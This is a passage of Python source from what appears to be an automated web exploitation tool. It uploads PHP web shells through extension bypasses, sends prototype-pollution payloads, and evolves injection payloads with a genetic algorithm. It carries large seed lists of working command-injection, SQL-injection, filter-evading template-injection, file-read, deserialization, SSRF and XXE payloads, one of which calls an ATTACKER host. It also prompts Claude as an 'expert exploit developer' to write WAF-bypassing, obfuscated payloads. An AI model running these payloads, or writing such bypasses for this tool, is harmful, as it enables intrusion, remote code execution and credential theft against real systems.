            body_text = ep_info.get('body', '') if isinstance(ep_info, dict) else str(ep_info)

            # Upload probe on any page with an upload form
            if ('upload' in ep_path.lower() or 'type="file"' in body_text or
                'enctype="multipart' in body_text):
                if not any(p.endpoint == ep_path and 'UPLOAD:' in p.payload for p in probes):
                    self._log(f'  FINAL SWEEP: Upload probe on {ep_path}', '96')
                    # Find upload form action
                    upload_url = ep_path
                    for form_action in re.findall(r'action=["\']([^"\']*)["\']', body_text):
                        if form_action:
                            upload_url = form_action if form_action.startswith('/') else '/' + form_action
                            break

                    for ext in ['.phtml', '.php5', '.phar', '.inc', '.PhP', '.php.jpg']:
                        filename = f'shell{ext}'
                        shell_content = '<?php system($_GET["c"]); ?>'
                        boundary = '----ARESUpload'
                        mp_body = (
                            f'--{boundary}\r\n'
                            f'Content-Disposition: form-data; name="file"; filename="{filename}"\r\n'
                            f'Content-Type: application/octet-stream\r\n\r\n'
                            f'{shell_content}\r\n'
                            f'--{boundary}--\r\n'
                        )
                        try:
                            ust, ubody, utm = await self._fetch(
                                upload_url, method='POST', body=mp_body,
                                headers={'Content-Type': f'multipart/form-data; boundary={boundary}'})
                            if ust == 200 and ('uploaded' in ubody.lower() or filename in ubody):
                                self._log(f'  📁 UPLOAD OK: {filename}', '92')
                                for udir in ['/uploads/', '/upload/', '/files/']:
                                    surl = f'{udir}{filename}?c=id'
                                    sst, sbody, _ = await self._fetch(surl)
                                    if 'uid=' in sbody and 'gid=' in sbody:
                                        self._log(f'  🔥 UPLOAD RCE! {filename} → {surl}', '91')
                                        probe = Probe(payload=f'UPLOAD:{filename}', param='file',
                                                      endpoint=upload_url, status=sst, body=sbody[:500],
                                                      time_ms=utm, rce=True, reflected=True)
                                        probes.append(probe)
                                        self.discoveries.append(ZeroDayResult(
                                            payload=f'UPLOAD:{filename} → {surl}',
                                            endpoint=upload_url, param='file',
                                            vuln_type='file_upload', rce=True, fitness=1.0,
                                            mutations_from_parent=[f'ext_bypass:{ext}'],
                                            parent_payload=shell_content, generation=0,
                                            discovery_time=time.time()))
                                        self.db.record_discovery(
                                            target=self.target, port=self.port,
                                            endpoint=upload_url, param='file',
                                            payload=f'{filename}', vuln_type='file_upload',
                                            rce=True, fitness=1.0,
                                            notes=f'Extension bypass: {ext} → shell at {surl}')
                                        break
                        except:
                            pass

            # JSON API probe on any API-like endpoint
            if '/api' in ep_path.lower() and not any(p.endpoint == ep_path and 'JSON:' in p.payload for p in probes):
                for api_path in [ep_path, ep_path + '/merge', ep_path + '/config']:
                    for jp in ['{"__proto__":{"admin":true}}',
                               '{"__proto__":{"rce":true}}',
                               '{"__proto__":{"polluted":true}}',
                               '{"__proto__":{"isAdmin":true,"role":"admin"}}',
                               '{"constructor":{"prototype":{"admin":true}}}',
                               # Nested bypasses (evade top-level __proto__ strip)
                               '{"a":{"__proto__":{"admin":true}}}',
                               '{"a":{"__proto__":{"rce":true}}}',
                               '{"x":{"constructor":{"prototype":{"admin":true}}}}',
                               '{"a":{"b":{"__proto__":{"admin":true}}}}',
                               '{"admin":true,"__proto__":null,"a":{"__proto__":{"rce":true}}}',
                               ]:
                        try:
                            cmd_url = api_path + ('&cmd=id' if '?' in api_path else '?cmd=id')
                            jst, jbody, jtm = await self._fetch(
                                cmd_url, method='POST', body=jp,
                                headers={'Content-Type': 'application/json'})
                            if 'uid=' in jbody and 'gid=' in jbody:
                                self._log(f'  🔥 JSON PROTO RCE! {api_path}', '91')
                                probe = Probe(payload=f'JSON:{jp[:60]}', param='json_body',
                                              endpoint=api_path, status=jst, body=jbody[:500],
                                              time_ms=jtm, rce=True, reflected=True)
                                probes.append(probe)
                                self.discoveries.append(ZeroDayResult(
                                    payload=jp, endpoint=api_path, param='json_body',
                                    vuln_type='prototype_pollution', rce=True, fitness=1.0,
                                    mutations_from_parent=['json_proto_pollution'],
                                    parent_payload=jp, generation=0,
                                    discovery_time=time.time()))
                                self.db.record_discovery(
                                    target=self.target, port=self.port,
                                    endpoint=api_path, param='json_body',
                                    payload=jp, vuln_type='prototype_pollution',
                                    rce=True, fitness=1.0,
                                    notes='Prototype pollution via JSON POST')
                        except:
                            pass

        self.probes = probes
        return probes

    # ═══════════════════════════════════════════════════════════
    #  PHASE 2: VULNERABILITY PREDICTION
    #  Analyze probe results to predict where vulns exist.
    # ═══════════════════════════════════════════════════════════

    async def predict_vulnerabilities(self) -> list[Prediction]:
        """Analyze probe results and predict vulnerabilities.

        Uses pattern matching + optional Claude AI for reasoning.
        """
        self._log('PREDICTING vulnerabilities from probe data...', '95')

        predictions = []

        # Group probes by (endpoint, param)
        by_ep_param = {}
        for probe in self.probes:
            key = (probe.endpoint, probe.param)
            by_ep_param.setdefault(key, []).append(probe)

        for (endpoint, param), probes in by_ep_param.items():
            evidence = []
            scores = {
                'cmdi': 0.0, 'sqli': 0.0, 'ssti': 0.0,
                'path': 0.0, 'deser': 0.0, 'xss': 0.0,
            }

            for probe in probes:
                # ── UNIVERSAL RCE DETECTION ──
                # Use the rce flag set during probing (checks full body, not truncated)
                if probe.rce:
                    scores['cmdi'] = 1.0
                    evidence.append(f'CONFIRMED RCE: {probe.payload[:40]}')

                # ── CMDi signals ──
                cmdi_payloads = ('; id', '| id', '$(id)', '`id`', '%0aid', '\nid',
                                 '127.0.0.1\nid', '127.0.0.1%0aid', '8.8.8.8$(id)',
                                 'uptime\nid', '/bin/id')
                is_cmdi_probe = (probe.payload in cmdi_payloads or
                                 'cmdi' in probe.payload or
                                 any(p in probe.payload for p in ['%0a', '$(', '`', '; id', '| id']))
                if is_cmdi_probe:
                    if probe.rce or (probe.reflected and 'uid=' in probe.body):
                        scores['cmdi'] = 1.0  # Direct RCE!
                        evidence.append(f'CMDi RCE: {probe.payload}')
                    elif not probe.blocked and probe.status == 200:
                        scores['cmdi'] = max(scores['cmdi'], 0.3)
                        evidence.append(f'CMDi not blocked: {probe.payload}')
                    elif probe.blocked:
                        scores['cmdi'] = max(scores['cmdi'], 0.1)
                        evidence.append(f'CMDi filtered: {probe.payload}')

                # ── SQLi signals ──
                if "'" in probe.payload or 'OR' in probe.payload or 'SLEEP' in probe.payload:
                    if probe.error and any(w in probe.body.lower() for w in ['mysql', 'syntax', 'sql', 'postgres', 'oracle']):
                        scores['sqli'] = max(scores['sqli'], 0.7)
                        evidence.append(f'SQLi error disclosure: DB error in response')
                    elif probe.time_ms > 2500 and 'SLEEP' in probe.payload:
                        scores['sqli'] = max(scores['sqli'], 0.8)
                        evidence.append(f'SQLi time-based blind: {probe.time_ms:.0f}ms delay')
                    elif probe.reflected:
                        scores['sqli'] = max(scores['sqli'], 0.3)
                        evidence.append(f'SQLi input reflected')

                # ── SSTI signals ──
                if '{{' in probe.payload or '${' in probe.payload:
                    # Only count '49' as SSTI if body is small (not phpinfo/large pages)
                    if (re.search(r'(?<![#0-9a-fA-F])49(?![0-9a-fA-F])', probe.body) is not None
                            and '7*7' not in probe.body and len(probe.body) < 3000):
                        scores['ssti'] = 0.9  # Math evaluated!
                        evidence.append(f'SSTI confirmed: {{{{7*7}}}} = 49')
                    elif probe.reflected and len(probe.body) < 3000:
                        scores['ssti'] += 0.2

                # ── LFI signals ──
                if '../' in probe.payload:
                    if 'root:' in probe.body and '/bin/' in probe.body:
                        scores['path'] = 0.95  # File read!
                        evidence.append('LFI confirmed: /etc/passwd read')
                    elif not probe.blocked:
                        scores['path'] += 0.2

                # ── Deser signals ──
                if 'O:' in probe.payload or 'stdClass' in probe.payload:
                    if not probe.blocked and probe.status != 404:
                        scores['deser'] += 0.2
                        evidence.append('Deser: PHP serialized data accepted')

            # Create predictions for high-confidence vulns
            for vuln_type, score in scores.items():
                if score >= 0.1:
                    pred = Prediction(
                        vuln_type=vuln_type,
                        endpoint=endpoint,
                        param=param,
                        confidence=min(score, 1.0),
                        evidence=evidence,
                    )
                    predictions.append(pred)

        # ML-BASED PREDICTION: use the trained exploit pattern model
        # This adds predictions based on patterns learned from 2000+ real exploits
        if self.predictor and self.predictor.pattern_db.records:
            self._log('Running ML exploit predictor...', '95')
            for (endpoint, param), probes in by_ep_param.items():
                # Get the response body from any probe
                body = ''
                status = 200
                for p in probes:
                    if p.body:
                        body = p.body
                        status = p.status
                        break
                if not body:
                    continue

                # Run the trained model
                ml_pred = self.predictor.predict_from_response(
                    status, body, endpoint=endpoint, param=param)

                if ml_pred['confidence'] > 0.3:
                    # Cap ML confidence at 0.5 so probe-confirmed vulns always rank higher
                    capped_conf = min(ml_pred['confidence'], 0.5)
                    # Only add if we don't already have a probe-based prediction for this ep+param
                    already_has = any(p.endpoint == endpoint and p.param == param
                                     and p.confidence > capped_conf for p in predictions)
                    if not already_has:
                        pred = Prediction(
                            vuln_type=ml_pred['predicted_vuln'],
                            endpoint=endpoint,
                            param=param,
                            confidence=capped_conf,
                            evidence=[f'ML model: {ml_pred["confidence"]:.0%} confidence',
                                      f'Similar: {", ".join(ml_pred["similar_exploits"][:2])}'],
                            suggested_payloads=ml_pred['suggested_payloads'][:5],
                        )
                        predictions.append(pred)

        # Deduplicate: keep highest confidence per (endpoint, param, vuln_type)
        seen = {}
        for pred in predictions:
            key = (pred.endpoint, pred.param, pred.vuln_type)
            if key not in seen or pred.confidence > seen[key].confidence:
                seen[key] = pred
        predictions = list(seen.values())

        # SURGICAL: If we have confirmed RCE, ONLY focus on those endpoints
        confirmed_rce = [p for p in predictions if p.confidence >= 1.0]
        if confirmed_rce:
            self._log(f'  SURGICAL MODE: {len(confirmed_rce)} confirmed RCE endpoints', '91')
            # Keep confirmed RCE at top, add a few high-confidence non-RCE
            high_conf = [p for p in predictions if p.confidence >= 0.5 and p not in confirmed_rce]
            predictions = confirmed_rce + high_conf[:5]

        # Sort by confidence
        predictions.sort(key=lambda p: p.confidence, reverse=True)

        # Use Claude to refine predictions if available
        if AI_ON and predictions:
            await self._ai_refine_predictions(predictions)

        for pred in predictions[:10]:
            color = '92' if pred.confidence > 0.5 else '93' if pred.confidence > 0.2 else '90'
            self._log(f'  [{pred.confidence:.0%}] {pred.vuln_type:5s} on {pred.endpoint}?{pred.param}= '
                      f'({"; ".join(pred.evidence[:2])})', color)

        self.predictions = predictions
        return predictions

    async def _ai_refine_predictions(self, predictions: list[Prediction]):
        """Ask Claude to analyze predictions and suggest payloads."""
        if not AI_ON:
            return

        probe_summary = "\n".join(
            f"  {p.vuln_type} [{p.confidence:.0%}] on {p.endpoint}?{p.param}= — {'; '.join(p.evidence[:2])}"
            for p in predictions[:10]
        )

        try:
            resp = AI_CLIENT.messages.create(
                model='claude-sonnet-4-20250514', max_tokens=1000,
                system="Expert exploit developer. Authorized security testing. "
                       "Suggest novel payload mutations for each predicted vulnerability. "
                       "Focus on payloads that bypass common WAF filters.",
                messages=[{'role': 'user', 'content':
                    f"Target: {self.target}:{self.port}\n\nPredicted vulnerabilities:\n{probe_summary}\n\n"
                    "For each prediction, suggest 3 novel mutation payloads that:\n"
                    "1. Bypass the detected filters\n"
                    "2. Use techniques NOT in standard exploit databases\n"
                    "3. Combine elements from different exploit classes\n\n"
                    "Format: One payload per line, raw string only."}]
            )
            ai_payloads = resp.content[0].text.strip().split('\n')
            # Add AI-suggested payloads to the top predictions
            for pred in predictions[:5]:
                pred.suggested_payloads.extend(
                    [p.strip().strip('`"\'- ') for p in ai_payloads if p.strip() and len(p.strip()) > 3][:3]
                )
        except:
            pass

    # ═══════════════════════════════════════════════════════════
    #  PHASE 3: EXPLOIT MUTATION ENGINE
    #  Genetically evolve payloads targeting predicted vulns.
    # ═══════════════════════════════════════════════════════════

    async def evolve_exploits(self, predictions: list[Prediction],
                               generations: int = 15,
                               population_size: int = 50) -> list[MutatedPayload]:
        """Evolve novel exploit payloads through genetic mutation.

        Takes seed payloads from predictions and mutates them through
        multiple generations. Survivors are payloads that get closest
        to RCE. Winners are payloads that achieve it.

        Adaptive: tracks which mutations produce highest fitness and
        biases toward them. Uses Claude AI every few generations to
        generate smart mutations based on response patterns.
        """
        self._log(f'EVOLVING exploits ({generations} gen, pop={population_size})...', '91')

        # Build initial population from prediction-specific seeds
        population = []
        vuln_types_seen = set()
        for pred in predictions[:8]:
            seeds = self._get_seeds(pred.vuln_type)
            seeds.extend(pred.suggested_payloads)
            vuln_types_seen.add(pred.vuln_type)
            for seed in seeds[:8]:
                population.append(MutatedPayload(
                    dna=seed, parent=seed, generation=0))

        # Pad population with diverse seeds
        while len(population) < population_size:
            pred = random.choice(predictions[:8]) if predictions else None
            vtype = pred.vuln_type if pred else 'cmdi'
            seeds = self._get_seeds(vtype)
            seed = random.choice(seeds)
            population.append(MutatedPayload(dna=seed, parent=seed, generation=0))

        best_fitness = 0
        discoveries = []
        response_log = []  # Track responses for Claude analysis

        async def _eval_payload(payload, pred):
            """Evaluate a single payload against a single prediction endpoint."""
            test_dna = payload.dna
            if pred.param in ('target', 'host', 'ip', 'domain', 'check') and \
               not test_dna.startswith(('127', '8.8', 'uptime', 'hostname')):
                test_dna = '127.0.0.1\n' + test_dna
            enc = urllib.parse.quote(test_dna)
            sep = '&' if '?' in pred.endpoint else '?'
            url = f'{pred.endpoint}{sep}{pred.param}={enc}'
            st, body, time_ms = await self._fetch(url)
            return payload, pred, test_dna, st, body, time_ms

        for gen in range(generations):
            # ── ASYNC BATCH: evaluate all unscored payloads concurrently ──
            gen_responses = []
            unscored = [p for p in population if p.fitness == 0]

            if unscored:
                # Build all tasks: each unscored payload × top 3 predictions
                eval_tasks = [
                    _eval_payload(payload, pred)
                    for payload in unscored
                    for pred in predictions[:3]
                ]
                # Run in batches of 30 concurrent requests
                BATCH = 30
                all_results = []
                for i in range(0, len(eval_tasks), BATCH):
                    batch_results = await asyncio.gather(
                        *eval_tasks[i:i+BATCH], return_exceptions=True)
                    all_results.extend(batch_results)
                    await asyncio.sleep(0.005)

                # Process results
                for result in all_results:
                    if isinstance(result, Exception):
                        continue
                    payload, pred, test_dna, st, body, time_ms = result
                    if st == 0:
                        continue

                    # Also test via POST form if GET didn't work
                    if st == 404 or (st == 200 and len(body) < 20):
                        enc_post = urllib.parse.quote(test_dna)
                        post_body = f'{pred.param}={enc_post}'
                        st, body, time_ms = await self._fetch(
                            pred.endpoint, method='POST', body=post_body,
                            headers={'Content-Type': 'application/x-www-form-urlencoded'})

                    # Test via JSON POST (for prototype pollution, API endpoints)
                    if pred.vuln_type in ('prototype_pollution', 'deser', 'api_abuse') or \
                       '/api/' in pred.endpoint or 'json' in pred.endpoint.lower():
                        json_payloads = [
                            test_dna,  # Raw payload as JSON body
                            f'{{"{pred.param}": "{test_dna}"}}',
                            '{"__proto__":{"admin":true}}',
                            '{"__proto__":{"rce":true}}',
                            '{"__proto__":{"isAdmin":true,"role":"admin"}}',
                            '{"constructor":{"prototype":{"admin":true}}}',
                        ]
                        for jp in json_payloads:
                            try:
                                jst, jbody, jtm = await self._fetch(
                                    pred.endpoint + ('&cmd=id' if '?' in pred.endpoint else '?cmd=id'),
                                    method='POST', body=jp,
                                    headers={'Content-Type': 'application/json'})
                                if 'uid=' in jbody and 'gid=' in jbody:
                                    st, body, time_ms = jst, jbody, jtm
                                    break
                                elif jst == 200 and len(jbody) > len(body):
                                    st, body, time_ms = jst, jbody, jtm
                            except:
                                pass

                    # Score fitness (granular scoring)
                    if 'uid=' in body and 'gid=' in body:
                        payload.fitness = 1.0
                        payload.rce = True
                    elif 'root:' in body and '/bin/' in body:
                        payload.fitness = max(payload.fitness, 0.9)
                    elif (re.search(r'(?<![#0-9a-fA-F])49(?![0-9a-fA-F])', body) is not None
                          and '7*7' not in body and len(body) < 5000):
                        payload.fitness = max(payload.fitness, 0.7)
                    # SQLi data exfiltration (tables, columns, credentials)
                    elif any(w in body.lower() for w in ['information_schema', 'table_name', 'column_name']):
                        payload.fitness = max(payload.fitness, 0.85)
                        payload.rce = True  # Count SQLi data leak as success
                    elif any(w in body.lower() for w in ['password', 'secret', 'admin']) and len(body) > 200:
                        payload.fitness = max(payload.fitness, 0.6)
                    elif st == 500 and any(w in body.lower() for w in ['error', 'exception', 'traceback']):
                        payload.fitness = max(payload.fitness, 0.45)
                    elif st == 500:
                        payload.fitness = max(payload.fitness, 0.35)
                    elif 'syntax' in body.lower() or 'mysql' in body.lower():
                        payload.fitness = max(payload.fitness, 0.4)
                    elif time_ms > 3000 and 'sleep' in test_dna.lower():
                        payload.fitness = max(payload.fitness, 0.5)  # Time-based detection
                    # Auth bypass success
                    elif any(w in body.lower() for w in ['admin_access', 'welcome, admin', 'welcome admin',
                            'administrator', 'dashboard', 'logged in', 'admin panel', 'admin access']):
                        payload.fitness = max(payload.fitness, 0.8)
                        payload.rce = True  # Auth bypass counts as success
                    elif any(w in body.lower() for w in ['blocked', 'waf', 'forbidden']):
                        payload.fitness = max(payload.fitness, 0.1)
                    elif st == 200 and len(body) > 50:
                        payload.fitness = max(payload.fitness, 0.05)

                    # Track for adaptive mutation
                    for mut in payload.mutations:
                        self._record_mutation_fitness(mut, payload.fitness)

                    # Log response for Claude analysis
                    if payload.fitness > 0.2 or st == 500:
                        gen_responses.append({
                            'payload': test_dna[:100], 'status': st,
                            'body_preview': body[:200], 'fitness': payload.fitness,
                            'endpoint': pred.endpoint, 'param': pred.param,
                            'mutations': payload.mutations[-3:],
                        })

                    if payload.rce:
                        self._log(f'  🔥 GEN {gen}: ZERO-DAY RCE! {payload.dna[:60]}', '91')
                        self._log(f'     Mutations: {" → ".join(payload.mutations[:8])}', '92')
                        zd = ZeroDayResult(
                            payload=payload.dna,
                            endpoint=pred.endpoint,
                            param=pred.param,
                            vuln_type=pred.vuln_type,
                            rce=True,
                            fitness=1.0,
                            mutations_from_parent=payload.mutations,
                            parent_payload=payload.parent,
                            generation=gen,
                            discovery_time=time.time(),
                        )
                        discoveries.append(zd)
                        self.db.record_discovery(
                            target=self.target, port=self.port,
                            endpoint=pred.endpoint, param=pred.param,
                            payload=payload.dna, vuln_type=pred.vuln_type,
                            rce=True, fitness=1.0, generation=gen,
                            parent_payload=payload.parent,
                            mutations=payload.mutations,
                        )
                        break

                await asyncio.sleep(0.005)

            # Track progress
            gen_best = max(p.fitness for p in population)
            avg_fitness = sum(p.fitness for p in population) / len(population)
            if gen_best > best_fitness:
                best_fitness = gen_best
            self._log(f'  Gen {gen}: best={gen_best:.2f} avg={avg_fitness:.3f} '
                      f'pop={len(population)}', '93')

            # If we got RCE, keep going to find MORE zero-days
            if discoveries and gen > 5:
                break

            # ── CLAUDE AI: Every 4 generations, ask Claude to generate targeted mutations ──
            if AI_ON and gen > 0 and gen % 4 == 0 and gen_responses:
                ai_payloads = await self._ai_generate_mutations(gen_responses, predictions)
                if ai_payloads:
                    self._log(f'  AI injected {len(ai_payloads)} smart mutations', '95')
                    for ap in ai_payloads[:10]:
                        population.append(MutatedPayload(
                            dna=ap, parent='claude-ai', mutations=['ai_generated'],
                            generation=gen + 1))

            # ── Selection: keep top 50% ──
            population.sort(key=lambda p: p.fitness, reverse=True)
            survivors = population[:population_size // 2]

            # Determine dominant vuln type for targeted mutations
            dom_vuln = 'cmdi'
            if predictions:
                dom_vuln = predictions[0].vuln_type

            # ── Mutation: create offspring (adaptive) ──
            offspring = []
            for parent in survivors:
                child = self._mutate(parent, vuln_type=dom_vuln)
                offspring.append(child)
                # Top performers get double mutation chance
                if parent.fitness > 0.3:
                    child2 = self._mutate(parent, vuln_type=dom_vuln)
                    offspring.append(child2)

            # ── Crossover: breed pairs ──
            if len(survivors) >= 2:
                for _ in range(population_size // 4):
                    p1, p2 = random.sample(survivors[:10], 2)
                    child = self._crossover(p1, p2, gen + 1)
                    offspring.append(child)

            # ── Immigration: fresh seeds from pattern DB ──
            for _ in range(max(3, population_size // 8)):
                pred = random.choice(predictions[:5]) if predictions else None
                vtype = pred.vuln_type if pred else 'cmdi'
                seed = random.choice(self._get_seeds(vtype))
                immigrant = MutatedPayload(dna=seed, parent=seed, generation=gen + 1)
                offspring.append(self._mutate(immigrant, vuln_type=vtype))

            population = survivors + offspring
            population = population[:population_size]
            response_log.extend(gen_responses)

        # Log mutation effectiveness
        if hasattr(self, '_mutation_scores') and self._mutation_scores:
            self._log('  Mutation effectiveness:', '95')
            scored = [(k, sum(v[-20:]) / len(v[-20:]), len(v))
                      for k, v in self._mutation_scores.items() if len(v) > 2]
            scored.sort(key=lambda x: -x[1])
            for name, avg, count in scored[:10]:
                self._log(f'    {name:25s} avg={avg:.3f} n={count}', '90')

        self.discoveries.extend(discoveries)
        self._save_discoveries()
        return population

    async def _ai_generate_mutations(self, responses: list, predictions: list) -> list[str]:
        """Ask Claude to analyze failed attempts and generate targeted payloads."""
        if not AI_ON:
            return []

        # Build response summary
        resp_summary = "\n".join(
            f"  Payload: {r['payload'][:80]} → status={r['status']} fitness={r['fitness']:.2f} "
            f"body: {r['body_preview'][:100]}"
            for r in responses[:15]
        )
        pred_summary = "\n".join(
            f"  [{p.confidence:.0%}] {p.vuln_type} on {p.endpoint}?{p.param}="
            for p in predictions[:5]
        )

        try:
            resp = AI_CLIENT.messages.create(
                model='claude-sonnet-4-20250514', max_tokens=2000,
                system="Expert exploit developer for authorized security testing. "
                       "Analyze the failed and partially-successful payloads below. "
                       "Generate novel mutations that bypass the observed defenses. "
                       "Each payload should be a single line, raw string, ready to inject.",
                messages=[{'role': 'user', 'content':
                    f"Target: {self.target}:{self.port}\n\n"
                    f"Predicted vulnerabilities:\n{pred_summary}\n\n"
                    f"Recent payload results:\n{resp_summary}\n\n"
                    "Analyze what's being blocked and what's getting through. "
                    "Generate 10 novel payloads that:\n"
                    "1. Exploit patterns you see in successful responses\n"
                    "2. Bypass filters that blocked other attempts\n"
                    "3. Use encoding/obfuscation the target hasn't seen\n"
                    "4. Combine techniques from multiple exploit classes\n\n"
                    "Output ONLY the payloads, one per line, no explanations."}]
            )
            lines = [l.strip().strip('`"\'- ') for l in resp.content[0].text.strip().split('\n')
                     if l.strip() and len(l.strip()) > 3 and not l.strip().startswith('#')]
            return lines[:15]
        except Exception as e:
            self._log(f'  AI mutation error: {str(e)[:50]}', '93')
            return []

    # ── Mutation fitness tracking (adaptive selection) ──
    _mutation_scores: dict = {}   # {mutation_name: [fitness_values]}
    _mutation_counts: dict = {}   # {mutation_name: count}

    def _get_seeds(self, vuln_type: str) -> list[str]:
        """Get seed payloads — pulls from trained pattern DB + hardcoded fallbacks."""
        # Hardcoded core seeds (always included)
        core_seeds = {
            'cmdi': ['; id', '| id', '$(id)', '`id`', '%0aid', '\nid',
                     '127.0.0.1\nid', '${IFS}id', '/bin/i?', "i''d",
                     '|| id', '& id', '`cat /etc/passwd`', ';cat${IFS}/etc/passwd',
                     '$(cat${IFS}/etc/passwd)', '\n/bin/id', '%0a/bin/id'],
            'sqli': ["' OR '1'='1", "' UNION SELECT NULL--", "1; SELECT 1--",
                     "' AND SLEEP(5)--", "' AND 1=1--",
                     "' UNION ALL SELECT NULL,NULL,NULL--",
                     "1' ORDER BY 10--", "admin'--", "-1 OR 1=1",
                     "1' AND '1'='1' UNION SELECT table_name FROM information_schema.tables--",
                     "' OR 1=1#", "1;WAITFOR DELAY '0:0:5'--"],
            'ssti': ['{{7*7}}', '${7*7}', '#{7*7}', '<%= 7*7 %>',
                     "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
                     "{{''.__class__.__mro__[1].__subclasses__()}}",
                     "${T(java.lang.Runtime).getRuntime().exec('id')}",
                     "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
                     "<#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}",
                     "{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}",
                     # WAF bypass SSTI — avoid {{, }}, __class__, __mro__, __subclasses__, config., request.
                     "{%set x=lipsum|attr('\\x5f\\x5fglobals\\x5f\\x5f')%}{%set o=x['os']%}{{o.popen('id').read()}}",
                     "{{lipsum|attr('\\x5f\\x5fglobals\\x5f\\x5f')|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('os')|attr('popen')('id')|attr('read')()}}",
                     "{{cycler|attr('\\x5f\\x5finit\\x5f\\x5f')|attr('\\x5f\\x5fglobals\\x5f\\x5f')|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('os')|attr('popen')('id')|attr('read')()}}",
                     "{{joiner|attr('\\x5f\\x5finit\\x5f\\x5f')|attr('\\x5f\\x5fglobals\\x5f\\x5f')|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('os')|attr('popen')('id')|attr('read')()}}",
                     "{{namespace|attr('\\x5f\\x5finit\\x5f\\x5f')|attr('\\x5f\\x5fglobals\\x5f\\x5f')|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('os')|attr('popen')('id')|attr('read')()}}",
                     "{%print(lipsum|attr('\\x5f\\x5fglobals\\x5f\\x5f'))|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('os')|attr('popen')('id')|attr('read')()%}",
                     ],
            'path': ['../../../etc/passwd', 'php://input',
                     'data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==',
                     'php://filter/convert.base64-encode/resource=/etc/passwd',
                     '....//....//....//etc/passwd', '..%252f..%252f..%252fetc/passwd',
                     '/proc/self/environ', '/var/log/apache2/access.log',
                     'php://filter/read=convert.base64-encode/resource=index.php',
                     '..\\..\\..\\etc\\passwd', '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd'],
            'deser': ['O:8:"stdClass":0:{}', '!!python/object/apply:os.system ["id"]',
                      'O:14:"SystemCommand":1:{s:7:"command";s:2:"id";}',
                      'rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==',
                      "cos\nsystem\n(S'id'\ntR.",
                      '{"__proto__":{"polluted":true}}',
                      '!!python/object/new:subprocess.check_output [["id"]]'],
            'xss': ['<script>alert(1)</script>', '<img onerror=alert(1) src=x>'],
            'ssrf': ['http://169.254.169.254/latest/meta-data/',
                     'http://127.0.0.1:6379/', 'gopher://127.0.0.1:6379/_INFO',
                     'http://[::1]/', 'http://0x7f000001/',
                     'http://2130706433/', 'dict://127.0.0.1:6379/INFO'],
            'xxe': ['<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>',
                    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://ATTACKER/evil.dtd">%xxe;]><root/>'],
            'file_upload': ['GIF89a<?php system($_GET["c"]); ?>',
                           '<?php system("id"); ?>'],
        }

        seeds = list(core_seeds.get(vuln_type, core_seeds['cmdi']))

        # Pull from trained exploit pattern DB (the 375+ patterns we've built)
        if self.predictor and self.predictor.pattern_db:
            db_payloads = self.predictor.pattern_db.get_payloads(vuln_type, limit=30)
            # Also check related types
            type_aliases = {
                'cmdi': ['rce', 'code_injection'],
                'path': ['lfi'],
                'lfi': ['path'],
                'auth': ['auth_bypass', 'privesc', 'authorization_bypass'],
            }
            for alias in type_aliases.get(vuln_type, []):
                db_payloads.extend(self.predictor.pattern_db.get_payloads(alias, limit=10))

            # Add unique payloads from DB
            seen = set(seeds)
            for p in db_payloads:
                if p and p not in seen and len(p) > 3:
                    seeds.append(p)
                    seen.add(p)

        # ── INJECT TIP PRECISION SEEDS (highest priority — front of list) ──
        # These are targeted payloads Claude generated for this specific stack
        if hasattr(self, '_tip_seeds') and self._tip_seeds:
            tip_seen = set(seeds)
            for p in reversed(self._tip_seeds):  # reversed so first tip = front
                if p and p not in tip_seen and len(p) > 3:
                    seeds.insert(0, p)
                    tip_seen.add(p)

        return seeds

    def _pick_mutation_op(self, vuln_type: str = 'cmdi') -> str:
        """Adaptively pick a mutation operator — biased toward ones that work."""
        # Universal operators (work for all types)
        universal = [
            'encode_url', 'encode_double', 'encode_hex', 'encode_unicode',
            'encode_base64', 'null_byte', 'case_swap', 'newline_variant',
            'concat_break', 'polyglot',
        ]
        # Vuln-specific operators
        specific = {
            'cmdi': ['separator_swap', 'ifs_inject', 'wrapper_add', 'glob_replace',
                     'cmdi_env_var', 'cmdi_brace_expand', 'cmdi_tab_inject',
                     'cmdi_wildcard', 'cmdi_heredoc', 'cmdi_proc_subst'],
            'sqli': ['sqli_comment_vary', 'sqli_case_mix', 'sqli_space_bypass',
                     'sqli_union_null', 'sqli_nested', 'sqli_hex_encode',
                     'sqli_time_vary', 'sqli_stacked', 'sqli_error_based'],
            'ssti': ['ssti_class_traverse', 'ssti_filter_bypass', 'ssti_attr_swap',
                     'ssti_engine_switch', 'ssti_concat', 'ssti_hex_chars'],
            'path': ['path_double_encode', 'path_null_byte', 'path_wrapper_switch',
                     'path_utf8_overlong', 'path_backslash', 'path_encoding_mix'],
            'deser': ['deser_gadget_swap', 'deser_prop_inject', 'deser_chain_extend',
                      'deser_base64_wrap', 'deser_type_juggle'],
            'ssrf': ['ssrf_ip_format', 'ssrf_protocol_swap', 'ssrf_redirect',
                     'ssrf_dns_rebind', 'ssrf_url_fragment'],
        }
        ops = universal + specific.get(vuln_type, [])

        # Adaptive: weight by historical fitness
        if not hasattr(self, '_mutation_scores'):
            self._mutation_scores = {}
            self._mutation_counts = {}

        if self._mutation_scores and random.random() < 0.7:
            # 70% of time: bias toward historically successful mutations
            weights = []
            for op in ops:
                scores = self._mutation_scores.get(op, [0.1])
                avg = sum(scores[-20:]) / len(scores[-20:])  # Recent average
                weights.append(avg + 0.05)  # Small floor so nothing goes to zero
            total = sum(weights)
            weights = [w / total for w in weights]
            return random.choices(ops, weights=weights, k=1)[0]
        else:
            return random.choice(ops)

    def _record_mutation_fitness(self, mutation_name: str, fitness: float):
        """Track which mutations produce the best results."""
        if not hasattr(self, '_mutation_scores'):
            self._mutation_scores = {}
            self._mutation_counts = {}
        self._mutation_scores.setdefault(mutation_name, []).append(fitness)
